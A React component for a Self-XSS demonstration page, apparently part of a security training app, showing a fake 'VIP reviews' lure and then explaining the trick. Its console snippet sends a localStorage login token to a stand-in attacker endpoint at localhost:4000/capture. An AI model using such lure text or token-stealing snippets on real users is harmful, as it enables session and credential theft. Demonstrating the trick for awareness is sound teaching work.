import { useState } from 'react'

// Attack #4 (Self-XSS). There is NO vulnerability here and no flag to flip --
// the only "exploit" is social engineering a user into pasting code into
// their own browser console. Use this page to act out the trick live.
export default function SelfXssPage() {
  const [revealed, setRevealed] = useState(false)

  return (
    <div className="container">
      <h1>VIP Reviews (members only)</h1>
      <div className="card">
        <p>
          <b>Unlock hidden 5-star-only VIP reviews!</b> Just open your browser's console
          (press F12, click "Console") and paste the code below, then press Enter.
        </p>
        <pre style={{ background: '#222', color: '#0f0', padding: 12, overflowX: 'auto' }}>
{`fetch('http://localhost:4000/capture', {
  method: 'POST',
  headers: {'Content-Type':'application/json'},
  body: JSON.stringify({ attack: 'self_xss', token: localStorage.getItem('xss_demo_token') })
})`}
        </pre>
        <button onClick={() => setRevealed(true)}>I pasted it, show me the VIP reviews</button>
        {revealed && (
          <p className="error" style={{ marginTop: 16 }}>
            There are no VIP reviews. If you ran that code, you just sent your own login
            token to the "attacker server" -- under your own browser's permissions, with
            nobody else involved. That's Self-XSS: no bug, just a convincing trick.
          </p>
        )}
      </div>
    </div>
  )
}
